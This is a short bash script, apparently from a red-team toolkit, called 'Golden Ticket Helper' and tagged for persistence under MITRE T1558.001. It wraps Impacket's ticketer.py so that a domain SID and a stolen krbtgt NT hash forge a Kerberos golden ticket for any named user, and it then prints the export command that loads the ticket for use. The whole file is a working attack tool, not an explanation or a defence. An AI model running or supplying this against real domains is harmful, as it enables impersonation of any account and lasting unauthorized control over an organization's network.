#!/usr/bin/env bash
# Script: Golden Ticket Helper
# Role: Persistence
# MITRE: T1558.001
# Description: Wrapper for ticketer.py
# Usage: ./golden-ticket.sh <domain> <sid> <krbtgt_hash> <user>

set -euo pipefail

# Colors
GREEN='\033[0;32m'
NC='\033[0m'

log_info() { echo -e "${GREEN}[INFO]${NC} $1"; }

main() {
    if [ $# -lt 4 ]; then
        echo "Usage: $0 <domain> <sid> <krbtgt_hash> <user>"
        exit 1
    fi
    
    local domain="$1"
    local sid="$2"
    local hash="$3"
    local user="$4"
    
    log_info "Generating Golden Ticket..."
    
    ticketer.py -nthash "$hash" \
                -domain-sid "$sid" \
                -domain "$domain" \
                "$user"
                
    log_info "Ticket generated. Export it with:"
    echo "export KRB5CCNAME=$(pwd)/${user}.ccache"
}

main "$@"
